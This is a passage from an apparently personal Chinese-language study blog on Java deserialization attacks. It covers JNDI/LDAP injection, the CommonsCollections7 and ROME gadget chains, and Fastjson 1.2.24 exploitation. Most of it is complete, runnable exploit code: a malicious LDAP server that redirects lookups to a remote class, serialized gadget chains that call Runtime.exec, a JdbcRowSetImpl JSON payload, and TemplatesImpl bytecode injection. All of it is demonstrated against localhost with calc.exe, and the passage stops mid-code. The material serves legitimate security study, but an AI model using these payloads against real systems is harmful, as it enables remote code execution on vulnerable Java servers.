JNDI下载 EvilObj.class → 加载类 → static 块执行
    ↓
new EvilObj() → 构造函数执行
    ↓
getObjectInstance(...) → 主恶意逻辑触发
```

## JNDI & LDAP

LDAP（Lightweight Directory Access Protocol，轻量级目录访问协议）是一种用于访问和管理分布式目录信息的应用协议。它是基于客户端-服务器架构设计的，允许用户通过网络访问和操作目录服务，如查询用户信息、认证、授权等。LDAP 可以实现Java对象的存储，所以能返回JNDI Reference对象，利用过程类似于RMI Reference，只不过协议换成了 `ldap://`，由攻击者控制的LDAP服务端返回一个恶意的JNDI Reference对象。

利用过程如下：

- 攻击者为易受攻击的JNDI查找方法提供了一个绝对的LDAP URL
- 服务器连接到由攻击者控制的LDAP服务器，该服务器返回恶意JNDI 引用
- 服务器解码JNDI引用
- 服务器从攻击者控制的服务器获取Factory类
- 服务器实例化Factory类
- 有效载荷得到执行

首先我们下一个3.1.1的[unboundid-ldapsdk](https://mvnrepository.com/artifact/com.unboundid/unboundid-ldapsdk/3.1.1)

然后我们来配置一个 LDAP 服务器，作用主要是配置一个内存中模拟的 LDAP 服务器，监听来自客户端的请求，当接收到搜索请求时，`OperationInterceptor` 会拦截并返回一个指向恶意类的引用。这些引用包含了恶意类的代码库 URL 和类名等信息。

```
package JNDI3;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.InMemoryDirectoryServerConfig;
import com.unboundid.ldap.listener.InMemoryListenerConfig;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPException;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;

import javax.net.ServerSocketFactory;
import javax.net.SocketFactory;
import javax.net.ssl.SSLSocketFactory;
import java.net.InetAddress;
import java.net.MalformedURLException;
import java.net.URL;

public class LdapServer {
    private static final String LDAP_BASE = "dc=example,dc=com";

    public static void main(String[] args) {

        String url = "http://127.0.0.1:9999/#EvilObj";
        int port = 39654;

        try {
            InMemoryDirectoryServerConfig config = new InMemoryDirectoryServerConfig(LDAP_BASE);
            config.setListenerConfigs(new InMemoryListenerConfig(
                    "listen",
                    InetAddress.getByName("0.0.0.0"),
                    port,
                    ServerSocketFactory.getDefault(),
                    SocketFactory.getDefault(),
                    (SSLSocketFactory) SSLSocketFactory.getDefault()));

            config.addInMemoryOperationInterceptor(new OperationInterceptor(new URL(url)));
            InMemoryDirectoryServer ds = new InMemoryDirectoryServer(config);
            System.out.println("Listening on 0.0.0.0:" + port);
            ds.startListening();

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private static class OperationInterceptor extends InMemoryOperationInterceptor {

        private URL codebase;

        public OperationInterceptor(URL cb) {
            this.codebase = cb;
        }

        /**
         * {@inheritDoc}
         *
         * @see com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor#processSearchResult(com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult)
         */
        @Override
        public void processSearchResult(InMemoryInterceptedSearchResult result) {
            String base = result.getRequest().getBaseDN();
            Entry e = new Entry(base);
            try {
                sendResult(result, base, e);
            } catch (Exception e1) {
                e1.printStackTrace();
            }

        }

        protected void sendResult(InMemoryInterceptedSearchResult result, String base, Entry e) throws LDAPException, MalformedURLException, MalformedURLException {
            URL turl = new URL(this.codebase, this.codebase.getRef().replace('.', '/').concat(".class"));
            System.out.println("Send LDAP reference result for " + base + " redirecting to " + turl);
            e.addAttribute("javaClassName", "Exploit");
            String cbstring = this.codebase.toString();
            int refPos = cbstring.indexOf('#');
            if (refPos > 0) {
                cbstring = cbstring.substring(0, refPos);
            }
            e.addAttribute("javaCodeBase", cbstring);
            e.addAttribute("objectClass", "javaNamingReference");
            e.addAttribute("javaFactory", this.codebase.getRef());
            result.sendSearchEntry(e);
            result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
        }

    }

}
```

接着配置客户端，主要是创建一个 `InitialContext` 实例并向 LDAP 服务器查询指定路径的条目（`ldap://127.0.0.1:39654/aaa`），服务器返回一个包含恶意类引用的 LDAP 响应，JNDI 会根据这些信息尝试加载并执行恶意类。

```
package JNDI;

import javax.naming.Context;
import javax.naming.InitialContext;

public class LdapClient {
    public static void main(String[] args) throws Exception {
        String url = "ldap://127.0.0.1:39654/aaa";  // 向LDAP服务器发送查询请求
        Context context = new InitialContext();
        context.lookup(url);  // 使用JNDI查询恶意类
    }
}
```

接着依次启动服务端和客户端即可：

![](./images/122.webp)

```
+------------------+                          +-------------------+
|                  |                          |                   |
|   LdapClient     |  ----(查询请求)--->      |   LdapServer      |
|                  |                          |                   |
|  1. 发起LDAP请求 |                          |  2. 返回恶意类引用 |
|                  |                          |                   |
+------------------+                          +-------------------+
        ^                                             |
        |    <----(恶意类引用)------                 |
        |                                            |
        |                                            v
        |                                    +-------------------+
        |                                    |  OperationInterceptor |
        |                                    |  3. 拦截请求并发送恶意类引用 |
        |                                    +-------------------+
        |                                             |
        v                                             |
  4. 客户端加载恶意类并执行                       |
        |-------------------------------------------->
        |
    5. 触发远程代码执行
```

## 后记

对于RMI，JDK 6u132, JDK 7u122, JDK 8u113 开始开始`com.sun.jndi.rmi.object.trustURLCodebase` 默认值为false，所以默认不信任远程代码的，无法加载远程 RMI 代码。

对于LDAP，在Oracle JDK 6u211、7u201、8u191、11.0.1之后，`com.sun.jndi.ldap.object.trustURLCodebase`属性的默认值被设置为false，对LDAP Reference远程工厂类的加载增加了限制

# CommonsCollections7

这次来到CC大家族中的CC7，CC7是从CC6改过来的，我本地的环境还是jdk 1.8.0_65和CC3.2.1，具体的gadget如下：

```
Gadget chain:
    Hashtable.readObject
        Hashtable.reconstitutionPut
            AbstractMapDecorator.equals
            AbstractMap.equals
               LazyMap.get()
                    ChainedTransformer.transform()
                      ConstantTransformer.transform()
                      InvokerTransformer.transform()
                        Method.invoke()
                          Class.getMethod()
                      InvokerTransformer.transform()
                        Method.invoke()
                          Runtime.getRuntime()
                      InvokerTransformer.transform()
                        Method.invoke()
                          Runtime.exec()
```

看gadget就看得出来，核心是用 `AbstractMap#equals` 触发到 `LazyMap#get` 方法进而触发transform方法进入利用链，然后就和CC1的后半段一样了：

```
Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{
                        String.class,
                        Class[].class}, new Object[]{"getRuntime",
                        new Class[0]}),
                new InvokerTransformer("invoke", new Class[]{Object.class,
                        Object[].class}, new Object[]{null, new Object[0]
                }),
                new InvokerTransformer("exec", new Class[]{String.class},
                        new String[]{
                                "calc.exe"}),
        };
```

那么我们就首先看到gadget的开头，`Hashtable#readObject`：

![](./images/123.webp)

主要就是触发了 `reconstitutionPut` ，继续跟一下：

![](./images/124.webp)

这里的关键是这个 `e.key.equals(key)`，而LazyMap里是没有equals方法的，所以它调用的其实是它的父类里的`AbstractMapDecorator#equals`

![](./images/125.webp)

它在这里调用了 `this.map.equals(object)`，我们构造恶意链的时候，会利用LazyMap的decorate将Hashtable属性传给map，所以这里调用的会是 `HashMap#equals`，而HashMap里其实也没有equals方法，这里调用的其实是继承来的 `AbstractMap#equals` ，这里可以触发 `LazyMap#get`，然后就可以触发transformer进而RCE了：

![](./images/126.webp)

现在回到开头，想要调用 `e.key.equals(key)`其实还必须满足 `e.hash == hash`，这里就需要用到一个trick，构造两个LazyMap，让两个LazyMap的hash恰好相等，再把LazyMap存入hashtable：

```
Map innerMap1 = new HashMap();
Map innerMap2 = new HashMap();
// Creating two LazyMaps with colliding hashes, in order to force element comparison during readObject
Map lazyMap1 = LazyMap.decorate(innerMap1, transformerChain);
lazyMap1.put("yy", 1);
Map lazyMap2 = LazyMap.decorate(innerMap2, transformerChain);
lazyMap2.put("zZ", 1);
Hashtable hashtable = new Hashtable();
hashtable.put(lazyMap1, 1);
hashtable.put(lazyMap2, 2);
Reflections.setFieldValue(transformerChain, "iTransformers", transformers);
```

但这里有个小问题，我们必须要在反序列化之前remove掉我们写入的yy，否则这里的equals就走不了了，key里会多一个yy：

![](./images/127.webp)

这是因为Hashtable调用put方法添加第二个元素的时候会根据key判断是否是同一元素，调用了equal就会插入”yy”，我们移除一下即可，现在完整代码如下：

```
package com.CC;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.Map;

public class CC7 {
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        Transformer transformerChain = new ChainedTransformer(new Transformer[]{});
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec",
                        new Class[]{String.class},
                        new String[]{"calc.exe"}),
                new ConstantTransformer(1)
        };

        Map innerMap1 = new HashMap();
        Map innerMap2 = new HashMap();

        Map lazyMap1 = LazyMap.decorate(innerMap1, transformerChain);
        lazyMap1.put("yy", 1);
        Map lazyMap2 = LazyMap.decorate(innerMap2, transformerChain);
        lazyMap2.put("zZ", 1);

        Hashtable table = new Hashtable();
        table.put(lazyMap1, 1);
        table.put(lazyMap2, 2);

        setFieldValue(transformerChain, "iTransformers", transformers);
        lazyMap2.remove("yy");
        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(table);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        ois.readObject();

    }
}
```

![](./images/128.webp)

# ROME链

## yso利用链

yso里的gadget如下：

```
 * TemplatesImpl.getOutputProperties()
 * NativeMethodAccessorImpl.invoke0(Method, Object, Object[])
 * NativeMethodAccessorImpl.invoke(Object, Object[])
 * DelegatingMethodAccessorImpl.invoke(Object, Object[])
 * Method.invoke(Object, Object...)
 * ToStringBean.toString(String)
 * ToStringBean.toString()
 * ObjectBean.toString()
 * EqualsBean.beanHashCode()
 * ObjectBean.hashCode()
 * HashMap<K,V>.hash(Object)
 * HashMap<K,V>.readObject(ObjectInputStream)
```

需要的依赖是[rome 1.0](https://mvnrepository.com/artifact/rome/rome/1.0)

从里往外看，可以看到我们的老朋友 `TemplatesImpl#getOutputProperties`，CB1里用过这东西，它能调用 `newTransformer` 进而触发 `TemplatesImpl` 链子。而触发 `TemplatesImpl#getOutputProperties` 的关键点在于 `ToStringBean#toString`：

![](./images/129.webp)

可以看到这里有一个 `getPropertyDescriptors`：

![](./images/130.webp)

这玩意儿的作用是分析类的结构，找出哪些方法是标准的 getter/setter 方法，接着在 `ToStringBean#toString` 的后面就用invoke进行触发了，所以我们只需要传入一个`OutputProperties`，接着 invoke 就会执行 `getOutputProperties`了。

在gadget里可以看到调用 `ToStringBean.toString(String)`之前还调用了一次`ToStringBean#toString()`：

![](./images/131.webp)

这东西的作用其实就是返回一个字符串，我们需要控制 `this._obj`是 `TemplatesImpl`，这样最后才能生成一个 `TemplatesImpl`。再往上走是 `ObjectBean.toString()`：

![](./images/132.webp)

这个类其实挺简单的，主要作用就是触发了 `ToStringBean#toSting`，再往上走找 `ObjectBean#toString` 的触发点 `EqualsBean#beanHashCode`：

![](./images/133.webp)

可以看到这个其实也挺简单的，我们只需要控制 `this._obj` 为 `ObjectBean` 就行了，那么再往上走，竟然回到了 `ObjectBean#hashCode`，直接copy一下图：

![](./images/132.webp)

确实存在了对 `beanHashCode` 的调用，而对 `HashCode` 的调用方法其实就多了，比如我们最开始学的URLDNS里，就利用了 `HashMap#ReadObject` 触发了 `hash` ，进而触发了 `hash` 里的 `HashCode`，当然，对 HashMap 直接 put 其实也会触发 HashCode，所以我们下面的代码其实会弹两次计算器：

```
package com.CC;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.ObjectBean;
import javassist.ClassPool;
import javassist.CtClass;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;

public class ROME {
    public static byte[] serialize(Object obj) throws Exception {
        ByteArrayOutputStream btout = new ByteArrayOutputStream();
        ObjectOutputStream objOut = new ObjectOutputStream(btout);
        objOut.writeObject(obj);
        return btout.toByteArray();
    }

    public static Object deserialize(byte[] serialized) throws Exception {
        ByteArrayInputStream btin = new ByteArrayInputStream(serialized);
        ObjectInputStream objIn = new ObjectInputStream(btin);
        Object o = objIn.readObject();
        return o;
    }

    public static void setFieldValue(Object obj, String name, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);

    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{code});
        setFieldValue(templates, "_name", "HelloTemplatesImpl");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        ObjectBean delegate = new ObjectBean(Templates.class, templates);
        ObjectBean root = new ObjectBean(ObjectBean.class, delegate);

        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put(root, "123");

        byte[] obj = serialize(hashMap);
        deserialize(obj);
    }

}
```

![](./images/134.webp)

## Hashtable 链

除了上面的打法，其实还有其他打法，并且能进一步压缩payload长度，比如现在介绍的 Hashtable 链：

```
Hashtable.readObject()
  Hashtable.reconstitutionPut()
  	AbstractMap.equals()
    EqualsBean.equals(TemplatesImpl)
      EqualsBean.beanEquals(TemplatesImpl)
        pReadMethod.invoke(_obj, NO_PARAMS)
        	TemplatesImpl.getOutputProperties()
```

可以看到这个链子长得就很像CC7了，都是 `Hashtable#readObject` => `Hashtable#reconstitutionPut` => `AbstractMap#equals`，不过这里利用的是 `EqualsBean#equals`，回到`AbstractMap#equals`，不过现在利用的是 `value.equals`，其实也就是 `EqualsBean.equals`：

![](./images/135.webp)

再去看看 `EqualsBean#equals`：

![](./images/136.webp)

这个代码很简单，就是返回了 `this.beanEquals(obj)`，也就是下面的 `EqualsBean#beanEquals`：

![](./images/137.webp)

逻辑和之前的 `ToStringBean#toString` 基本上一样的，找到标准的 getter/setter 方法然后invoke，所以还是和之前一样传入 `OutputProperties` 即可，然后就会调用 `getOutputProperties` 了

完整的代码如下：

```
package com.CC;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.syndication.feed.impl.EqualsBean;
import javassist.ClassPool;
import javassist.CtClass;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Hashtable;

public class ROME2 {
    public static byte[] serialize(Object obj) throws Exception {
        ByteArrayOutputStream btout = new ByteArrayOutputStream();
        ObjectOutputStream objOut = new ObjectOutputStream(btout);
        objOut.writeObject(obj);
        return btout.toByteArray();
    }

    public static Object deserialize(byte[] serialized) throws Exception {
        ByteArrayInputStream btin = new ByteArrayInputStream(serialized);
        ObjectInputStream objIn = new ObjectInputStream(btin);
        Object o = objIn.readObject();
        return o;
    }

    public static void setFieldValue(Object obj, String name, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(obj, value);

    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{code});
        setFieldValue(templates, "_name", "HelloTemplatesImpl");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());
        // 防止构造触发
        EqualsBean bean = new EqualsBean(String.class, "s");

        HashMap map1 = new HashMap();
        HashMap map2 = new HashMap();
        map1.put("yy", bean);
        map1.put("zZ", templates);
        map2.put("yy", templates);
        map2.put("zZ", bean);

        Hashtable table = new Hashtable();
        table.put(map1, "1");
        table.put(map2, "2");

        // 反射插入恶意代码
        setFieldValue(bean, "_beanClass", Templates.class);
        setFieldValue(bean, "_obj", templates);

        byte[] obj = serialize(table);
        deserialize(obj);

    }
}
```

![](./images/138.webp)

虽然构造equals时我们利用的是CC7里的Hashtable，利用Hashcode的碰撞来做，不过应该可以注意到这里我们每一次map都插入了两个元素，而CC7不需要，这里其实是为了保证beanEquals的时候bean2 != null，这样才能走进循环：

![](./images/139.webp)

不给hashMap传两个值，那么就会导致 `AbstractMap#equals` 里 `m.get` 拿不到值，自然后面的代码就执行不了了：

![](./images/140.webp)

# Fastjson反序列化

在我们学习反序列化的时候，不难想到一个问题，如果没有一个反序列化接口，再好的链子也打不通。在shiro里我们有一个非常好的载体，那就是rememberMe，他会自动进行反序列化，那我们挖的链子自然就有用了，而这里我们学习的Fastjson恰好就是这么一个非常好用的java反序列化载体。

首先去下一下依赖：[fastjson-1.2.24.jar](https://mvnrepository.com/artifact/com.alibaba/fastjson/1.2.24)

Fastjson 是阿里巴巴开发的一个 Java 序列化/反序列化 JSON 的高性能库，主要用于：

- 将 Java 对象转为 JSON 字符串（序列化）
- 将 JSON 字符串转为 Java 对象（反序列化）

其核心类是 `com.alibaba.fastjson.JSON`，Fastjson 还支持自动类型识别、深层嵌套结构、泛型、日期格式、`@JSONField` 注解等。

其中使用 `toJSONString` 可以把UserBean序列化成json，对应的有三种反序列化的方式：

- `JSON.parse(String)`： 返回 `Object`，需手动转型
- `JSON.parseObject(String)`：返回 `JSONObject`
- `JSON.parseObject(String, Class)`：返回自定义类实例

首先我们创建一个user类：

```
package com.fastjson;

public class user {
    private String name;
    private int age;
    private String hobby;

    public user() {
    }

    public user(String name, int age, String hobby) {
        this.name = name;
        this.age = age;
        this.hobby = hobby;
    }

    public String getName() {
        System.out.println("调用了getName");
        return name;
    }

    public void setName(String name) {
        System.out.println("调用了setName");
        this.name = name;
    }

    public int getAge() {
        return age;
    }

    public void setAge(int age) {
        this.age = age;
    }

    public String getHobby() {
        return hobby;
    }

    public void setHobby(String hobby) {
        this.hobby = hobby;
    }

    @Override
    public String toString() {
        return "user{" +
                "name='" + name + '\'' +
                ", age=" + age +
                ", hobby='" + hobby + '\'' +
                '}';
    }
}
```

接着做个测试：

```
package com.fastjson;

import com.alibaba.fastjson.JSON;

public class FastjsonParseDemo {
    public static void main(String[] args) {
        user user = new user("Fushuling", 21, "玩原神");

        String s1 = JSON.toJSONString(user);
        System.out.println(s1);
        System.out.println("-----------------------------------------------------");
        Object parse = JSON.parse(s1);
        System.out.println(parse);
        System.out.println(parse.getClass().getName());
        System.out.println("-----------------------------------------------------");
        Object parse1 = JSON.parseObject(s1);
        System.out.println(parse1);
        System.out.println(parse1.getClass().getName());
        System.out.println("-----------------------------------------------------");
        Object parse2 = JSON.parseObject(s1, Object.class);
        System.out.println(parse2);
        System.out.println(parse2.getClass().getName());
    }
}
```

![](./images/141.webp)

其中`JSON.toJSONString(user)`的功能为将类转换为json字符串，并且在**转换的同时自动调用了get方法**，可以想见，它会在java反序列化中扮演着极其重要的作用。

接着三行不同的parse代码，它们输出结果一致，都将json字符串转化为一个类，且是`JSONObject`类，实际上他们的实现有所不同，`parse`会转换为`@type`指定的类，`parseObject`会默认指定`JSONObject`类，而在`parseObject`参数中加一个类参数则会转换为其指定的类，比如这里我们就指定为了Object.class，这里就自动转化为了JSONObject。

接着我们再写一个测试代码：

```
package com.fastjson;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.serializer.SerializerFeature;

public class FastjsonParseDemo2 {
    public static void main(String[] args) {
        user user = new user("Fushuling", 21, "玩原神");

        String s1 = JSON.toJSONString(user, SerializerFeature.WriteClassName);
        System.out.println(s1);
        System.out.println("-----------------------------------------------------");
        Object parse = JSON.parse(s1);
        System.out.println(parse);
        System.out.println(parse.getClass().getName());
        System.out.println("-----------------------------------------------------");
        Object parse1 = JSON.parseObject(s1);
        System.out.println(parse1);
        System.out.println(parse1.getClass().getName());
        System.out.println("-----------------------------------------------------");
        Object parse2 = JSON.parseObject(s1, Object.class);
        System.out.println(parse2);
        System.out.println(parse2.getClass().getName());
    }
}
```

实际上我们只是在调用 `toJSONString` 的时候多加了一个参数 `SerializerFeature.WriteClassName`，但这次的执行结果要丰富多彩的多：

![](./images/142.webp)

首先可以看到，输出结果中带有一个`@type`参数，值为`user`类，很显然，是因为我们在 `toJSONString` 中加了 `SerializerFeature.WriteClassName`，它的作用是**将对象类型一起序列化并且会写入到`@type`字段中**。

调用 `JSON.parse(s1)` 的时候，因为json字符串中有`@type`，因此会自动执行指定类的set方法，并且会转换为 `@type` 指定类的类型，也就是这里的user类。

调用 `JSON.parseObject(s1)`的时候会自动执行 `@type` 指定类的get和set方法，并且转换为 `JSONObject` 类，我们去代码里看看为什么：

![](./images/143.webp)

看一眼就懂了，这里首先调用了一次 `parse`，所以率先调用了setName，接着这里调用了一次 `toJSON` 并且强制转换为`JSONObject`类，所以调用了一次getName。

最后调用 `JSON.parseObject(s1, Object.class)` 的时候只调用了setName，但是我们现在的类却变成了@type里指定的`com.fastjson.user`，**不再是`parseObject`参数里指定的JSONObject**，因此我们可以得出结论，@type里指定的类可以覆盖掉`parseObject`参数里的类，并且还会自动调用 getter/setter，显然，只要getter/setter有危害，我们就能实现一些非常危险的操作。

这里最后做一个总结：

- `parse("")` 会识别并调用目标类的特定 setter 方法及某些**特定条件**的 getter 方法
- `parseObject("")` 会调用反序列化目标类的特定 setter 和 getter 方法
- `parseObject("",class)` 会识别并调用目标类的特定 setter 方法及某些**特定条件**的 getter 方法

其中 getter 自动调用还需要满足以下条件：

- 方法名长度大于4
- 非静态方法
- 以get开头且第四个字母为大写
- 无参数传入
- 返回值类型继承自 `Collection Map AtomicBoolean AtomicInteger AtomicLong`

setter 自动调用需要满足以下条件：

- 方法名长度大于4
- 非静态方法
- 返回值为void或者当前类
- 以set开头且第四个字母为大写
- 参数个数为1个

除此之外Fastjson还有以下功能点：

1. 如果目标类中私有变量没有setter方法，但是在反序列化时仍想给这个变量赋值，则需要使用`Feature.SupportNonPublicField`参数
2. fastjson 在为类属性寻找getter/setter方法时，调用函数`com.alibaba.fastjson.parser.deserializer.JavaBeanDeserializer#smartMatch()`方法，会忽略`_ -`字符串
3. fastjson 在反序列化时，如果Field类型为byte[]，将会调用`com.alibaba.fastjson.parser.JSONScanner#bytesValue`进行base64解码，在序列化时也会进行base64编码

Fastjson的基础过完了，现在来聊聊它的利用方式，主要是两种：TemplatesImpl 和 JNDI注入

## JNDI注入

JNDI注入在上面的三种反序列化中均可使用，但是有jdk要求：8u161 < jdk < 8u191

这里主要用到的是 `JdbcRowSetImpl#connet`：

![](./images/144.webp)

可以发现这个方法里进行了 `lookup`，且参数来自于 `dataSource` ，这就是非常标准的jndi sink点了，再去找一个可以触发 `connet` 的地方，这里我们选择 `JdbcRowSetImpl`#`setAutoCommit`：

![](./images/145.webp)

由于`setAutoCommit`是 `setXXX` ，三种parse方式里都会自动调用，那么整个利用链其实就很简单了，构造一个恶意json序列化数据即可：

```
{
    "@type":"com.sun.rowset.JdbcRowSetImpl", //调用com.sun.rowset.JdbcRowSetImpl函数中的
    "dataSourceName":"ldap://127.0.0.1:1389/Exploit", // setdataSourceName函数 传入参数"ldap://127.0.0.1:1389/Exploit"
    "autoCommit":true // 再调用setAutoCommit函数，传入true
}
```

这里我本地用的是之前打[Certify](https://fushuling.com/index.php/2023/10/06/%e6%98%a5%e7%a7%8b%e4%ba%91%e5%a2%83%c2%b7certify/)的时候用的 `JNDIExploit-1.4-SNAPSHOT.jar`，但我发现这开发者好像删库了？

```
package com.fastjson;

import com.alibaba.fastjson.JSON;

public class jndi {
    public static void main(String[] args) {
        String exp = "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\", \"dataSourceName\":\"ldap://127.0.0.1:1389/Basic/Command/calc.exe\",\"autoCommit\":true}";
        JSON.parse(exp);
    }
}
```

![](./images/146.webp)

## TemplatesImpl

利用`TemplateImpl`进行字节码的加载的条件比较苛刻：

1. 服务端使用parseObject()时，必须使用如下格式才能触发漏洞： `JSON.parseObject(input, Object.class, Feature.SupportNonPublicField);`
2. 服务端使用parse()时，需要`JSON.parse(text1,Feature.SupportNonPublicField);`

因为payload需要赋值的一些属性为private属性，服务端必须添加特性才回去从json中恢复private属性的数据，所以其实实用价值很低。

我们之前利用 `TemplateImpl` 的时候，他利用链的最外层是一个 `getOutputProperties`，这里我们其实是用的一个原理，想办法让他自动调用 `OutputProperties` 的 `getter`，这里我发现huamang哥哥也copy的别人的，主要是这篇文章：<https://tttang.com/archive/1579/#toc_templatesimpl>，文中也有代码：

```
package com.fastjson;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.codec.binary.Base64;

public class testTemplateimpl {

    //最终执行payload的类的原始模型
    //ps.要payload在static模块中执行的话，原始模型需要用static方式。
    public static class lala {

    }

    //返回一个在实例化过程中执行任意代码的恶意类的byte码
    //如果对于这部分生成原理不清楚，参考以前的文章
    public static byte[] getevilbyte() throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass cc = pool.get(lala.class.getName());
        //要执行的最终命令
        String cmd = "java.lang.Runtime.getRuntime().exec(\"calc.exe\");";
        //之前说的静态初始化块和构造方法均可，这边用静态方法
        cc.makeClassInitializer().insertBefore(cmd);

        //设置不重复的类名
        String randomClassName = "LaLa" + System.nanoTime();
        cc.setName(randomClassName);
        //设置满足条件的父类
        cc.setSuperclass((pool.get(AbstractTranslet.class.getName())));
        //获取字节码
        byte[] lalaByteCodes = cc.toBytecode();

        return lalaByteCodes;
    }

    //生成payload，触发payload
    public static void poc() throws Exception {
        //生成攻击payload
        byte[] evilCode = getevilbyte();//生成恶意类的字节码
        String evilCode_base64 = Base64.encodeBase64String(evilCode);//使用base64封装
        final String NASTY_CLASS = "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl";
        String text1 = "{" +
                "\"@type\":\"" + NASTY_CLASS + "\"," +
                "\"_bytecodes\":[\"" + evilCode_base64 + "\"]," +
                "'_name':'a.b'," +
                "'_tfactory':{ }," +
                "'_outputProperties':{ }" +
                "}\n";
        //此处删除了一些我觉得没有用的参数（第二个_name，_version，allowedProtocols），并没有发现有什么影响
        System.out.println(text1);
        //服务端触发payload
        ParserConfig config = new ParserConfig();
        Object obj = JSON.parseObject(text1, Object.class, config, Feature.SupportNonPublicField);
    }

    //main函数调用以下poc而已
    public static void main(String args[]) {
        try {
            poc();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

![](./images/147.webp)

看了下文章，其实完全就是 `TemplatesImpl` 链，主要就是用 `getter` 触发了 `TemplatesImpl#getOutputProperties()`，在本文里已经出现过很多次了，那么我们直接看到为什么 FastJson 会自动触发 `getOutputProperties`：

```
public synchronized Properties getOutputProperties() {
        try {
            return newTransformer().getOutputProperties();
        }
        catch (TransformerConfigurationException e) {
            return null;
        }
    }
```

- [✔] 方法名长度大于等于4
- [✔] 非静态方法
- [✔] 以get开头且第4个字母为大写
- [✔] 无传入参数
- [✔] 返回值类型继承自Collection Map AtomicBoolean AtomicInteger AtomicLong（上面举例的时候说过Properties继承自Hashtables，实现了Map，所以符合）

那么为什么这个poc里的_bytecodes需要base64编码呢，往后跟了一下，发现是有个地方在字段的值从String恢复成`byte[]`，会经过一次base64解码：

![](./images/148.webp)

所以我们序列化的时候自然也要base64编码一次，感觉和之前的差不多，所以我拿之前的代码改了改自己写了个demo，果然能打通：

```
package com.fastjson;

import com.alibaba.fastjson.JSON;
import com.alibaba.fastjson.parser.Feature;
import com.alibaba.fastjson.parser.ParserConfig;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.codec.binary.Base64;

public class Template {
    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] evilCode = clazzz.toBytecode();
        String evilCode_base64 = Base64.encodeBase64String(evilCode);
        final String NASTY_CLASS = "com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl";
        String text1 = "{" +
                "\"@type\":\"" + NASTY_CLASS + "\"," +
                "\"_bytecodes\":[\"" + evilCode_base64 + "\"]," +
                "'_name':'HelloTemplatesImpl'," +
                "'_tfactory':{ }," +
                "'_outputProperties':{ }" +
